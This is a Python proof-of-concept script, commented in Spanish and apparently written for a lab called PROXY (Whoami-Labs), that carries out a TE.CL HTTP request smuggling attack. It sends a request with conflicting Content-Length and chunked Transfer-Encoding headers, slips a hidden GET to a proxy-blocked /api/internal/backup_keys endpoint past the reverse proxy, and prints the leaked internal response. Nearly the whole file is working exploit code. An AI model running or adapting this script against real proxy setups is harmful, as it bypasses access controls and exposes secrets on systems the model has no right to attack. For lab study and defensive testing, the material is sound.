#!/usr/bin/env python3
"""
PoC de HTTP Request Smuggling TE.CL para el laboratorio PROXY (Whoami-Labs).

El proxy inverso (HAProxy) prioriza la cabecera Transfer-Encoding: chunked,
mientras que el backend utiliza Content-Length. El primer chunk contiene una
peticion GET a /api/internal/backup_keys que el proxy bloquea si se envia
directamente.
"""
import argparse
import json
import socket


def read_response(sock, timeout=2.5):
    sock.settimeout(timeout)
    buf = b""
    while b"\r\n\r\n" not in buf:
        chunk = sock.recv(4096)
        if not chunk:
            return buf
        buf += chunk

    head, rest = buf.split(b"\r\n\r\n", 1)
    content_length = None
    for line in head.split(b"\r\n")[1:]:
        if line.lower().startswith(b"content-length:"):
            content_length = int(line.split(b":", 1)[1].strip())

    if content_length is not None:
        while len(rest) < content_length:
            chunk = sock.recv(4096)
            if not chunk:
                break
            rest += chunk

    return head + b"\r\n\r\n" + rest


def build_payload(host):
    smuggled = (
        f"GET /api/internal/backup_keys HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"X-Pad: "
    ).encode()
    suffix = b"\r\n\r\n"

    # El chunk debe medir 0x5c (92) bytes para que la linea "5c\r\n" ocupe
    # exactamente los 4 bytes que el backend leera como Content-Length.
    pad_len = 0x5C - len(smuggled) - len(suffix)
    chunk_data = smuggled + b"A" * pad_len + suffix
    assert len(chunk_data) == 0x5C

    body = b"5c\r\n" + chunk_data + b"\r\n0\r\n\r\n"
    payload = (
        b"POST / HTTP/1.1\r\n"
        + f"Host: {host}\r\n".encode()
        + b"Content-Length: 4\r\n"
        + b"Transfer-Encoding: chunked\r\n"
        + b"Connection: keep-alive\r\n\r\n"
        + body
    )
    return payload


def main():
    parser = argparse.ArgumentParser(description="TE.CL HTTP Request Smuggling PoC")
    parser.add_argument("host", nargs="?", default="172.17.0.2", help="IP o host del proxy")
    parser.add_argument("--port", type=int, default=80, help="Puerto del proxy")
    args = parser.parse_args()

    payload = build_payload(args.host)
    print(f"[*] Objetivo: http://{args.host}:{args.port}/")
    print("[*] Enviando POST / con Content-Length: 4 + Transfer-Encoding: chunked")
    print("[*] Chunk 0x5c (92 bytes) con GET /api/internal/backup_keys embebido")

    sock = socket.create_connection((args.host, args.port), timeout=4)
    sock.sendall(payload)

    r1 = read_response(sock)
    print(f"[+] Respuesta 1 (POST /): {r1.split(b'\r\n', 1)[0].decode('latin1')}")

    carrier = (
        f"GET /carrier HTTP/1.1\r\n"
        f"Host: {args.host}\r\n"
        f"Connection: close\r\n\r\n"
    ).encode()
    sock.sendall(carrier)

    r2 = read_response(sock)
    sock.close()

    status = r2.split(b"\r\n", 1)[0].decode("latin1")
    print(f"[+] Respuesta 2 (carrier /carrier -> smuggled): {status}")
    if b"\r\n\r\n" in r2:
        body = r2.split(b"\r\n\r\n", 1)[1].decode("utf-8", errors="replace")
        print("[+] Cuerpo de la respuesta interna:")
        try:
            print(json.dumps(json.loads(body), indent=2, ensure_ascii=False))
        except json.JSONDecodeError:
            print(body)


if __name__ == "__main__":
    main()
